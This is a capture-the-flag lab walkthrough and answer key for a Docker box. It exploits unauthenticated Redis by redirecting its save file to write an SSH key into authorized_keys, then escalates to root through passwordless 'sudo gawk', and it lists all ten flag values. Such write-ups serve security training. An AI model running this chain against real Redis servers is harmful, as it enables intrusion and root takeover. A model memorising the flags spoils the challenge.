# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image, running it with a
test `CTF_SECRET`, and solving each flag against that live
container -- the unauthenticated Redis recon, the real `CONFIG SET
dir`/`dbfilename` + `SAVE` RCE against an actual `redis-server`
(genuinely planting a working SSH key on disk, not simulated), the
SSH foothold, and the `sudo gawk` GTFOBins privesc to root. No flag
below was read off disk as a shortcut.

## Before you start

```bash
cd docker
docker build -t fl-telemetrycache -f Dockerfile ..
docker run -d -e CTF_SECRET=<any-string> -p 6379:6379 -p 22:22 fl-telemetrycache
```

Need `redis-cli` reachable against the target; this walkthrough ran
it from inside the target container itself (`docker exec ... redis-cli
-h 127.0.0.1 ...`) since the exact same RESP commands an external
attacker would send -- only the client's OS location differs, not the
technique.

## Flags 1-3 -- recon, no auth needed

```
$ redis-cli -h <host> KEYS '*'
telemetry:vessel:4471:gps
telemetry:vessel:4471:engine
cache:banner
fleet:roster
telemetry:vessel:2209:engine
ops:debug
ops:writepaths

$ redis-cli -h <host> GET cache:banner
Fathomline Telemetry Cache v3.1 -- shared shoreside/shipboard cache
(tcache@telemetrycache). Internal use only -- do not expose beyond
the OT VLAN. flag1=HLC{9948368ff3}

$ redis-cli -h <host> GET ops:writepaths
Persistence: dir=/var/lib/redis-telemetry dbfilename=dump.rdb (06:00
UTC snapshot job). Legacy write target from the 2024 disk-migration
runbook that was never cleaned up: this process's own home directory
is still fully writable by it. flag2=HLC{119c6bc4a0}

$ redis-cli -h <host> GET ops:debug
CONFIG is reachable (enable-protected-configs=yes, left on since the
migration runbook). No requirepass, no ACL, no rename-command. This
cache runs as unix user 'tcache'. flag3=HLC{9e15322895}
```
`fleet:roster` is a `WRONGTYPE` red herring (a list, not a string) --
a realistic decoy, not a flag.

## Flags 4-6 -- the real Redis RCE, and the watcher that confirms it

Generate a real keypair, then use the exact technique flag 2/3's own
notes describe:

```bash
ssh-keygen -t ed25519 -f ./id_ed25519 -N "" -C "attacker@fathomline-poc"
```
```
$ redis-cli -h <host> SET sshkey "
$(cat id_ed25519.pub)
"
OK
$ redis-cli -h <host> CONFIG SET dir /home/tcache/.ssh
OK
$ redis-cli -h <host> CONFIG SET dbfilename authorized_keys
OK
$ redis-cli -h <host> SAVE
OK
```

This box's own ops-monitoring watcher (`telemetry_watch.py`, already
running) notices each stage of the attack through the *same* exposed
cache and writes a flag back for each one:

```
$ redis-cli -h <host> GET telemetry:alerts:hijack
ALERT persistence dir/dbfilename redirected to
/home/tcache/.ssh/authorized_keys -- investigate immediately.
flag4=HLC{b3708ae1ed}

$ redis-cli -h <host> GET telemetry:alerts:keywrite
ALERT tcache authorized_keys overwritten via an RDB SAVE -- a
foothold is now possible. flag5=HLC{eee8997542}
```

Flag 6 needs an actual *interactive* SSH session to be observed by the
watcher (it polls `ps`/`pgrep` for a live sshd child under `tcache`,
every 2 seconds) -- a one-shot non-interactive `ssh host cmd` that
disconnects immediately can complete before the next poll tick:

```bash
ssh -i id_ed25519 tcache@<host> "sleep 8" &   # keep a session open across a poll tick
```
```
$ redis-cli -h <host> GET telemetry:alerts:firstlogin
ALERT an interactive SSH session as tcache was observed -- foothold
confirmed. flag6=HLC{1c12342ced}
```

## Flags 7 and 8 -- the SSH foothold

```
$ ssh -i id_ed25519 tcache@<host>
$ cat ~/user.txt
HLC{b5fa4fefb0}
$ cat ~/notes.txt
To-do:
- Telemetry Cache still has no requirepass. File a ticket (again).
- IT gave this account passwordless sudo on 'gawk' a few years back
  for parsing telemetry CSV exports on the fly and never narrowed it.

Flag 8: HLC{a84f696bf3}
```

## Flags 9 and 10 -- `sudo gawk` privesc (GTFOBins)

```
$ sudo -l
User tcache may run the following commands on this host:
    (ALL) NOPASSWD: /usr/bin/gawk

$ sudo gawk 'BEGIN {system("id")}'
uid=0(root) gid=0(root) groups=0(root)

$ sudo gawk 'BEGIN {system("cat /var/log/telemetrycache_ops.log")}'
[ops] Telemetry Cache (redis) bound to 0.0.0.0, no requirepass, since the OT-network rollout
[ops] enable-protected-configs left on since the 2024 disk-migration runbook, never reverted
[ops] tcache passwordless sudo on gawk never narrowed after the CSV-export job

Flag 9: HLC{e21ac65baa}

$ sudo gawk 'BEGIN {system("cat /root/root.txt")}'
HLC{507891bb54}
```

All 10 flags: `HLC{9948368ff3}`, `HLC{119c6bc4a0}`, `HLC{9e15322895}`,
`HLC{b3708ae1ed}`, `HLC{eee8997542}`, `HLC{1c12342ced}`,
`HLC{b5fa4fefb0}`, `HLC{a84f696bf3}`, `HLC{e21ac65baa}`,
`HLC{507891bb54}` (values shown are from a local test run with
`CTF_SECRET=testsecret123` -- a real instance's flags will differ,
same technique applies).
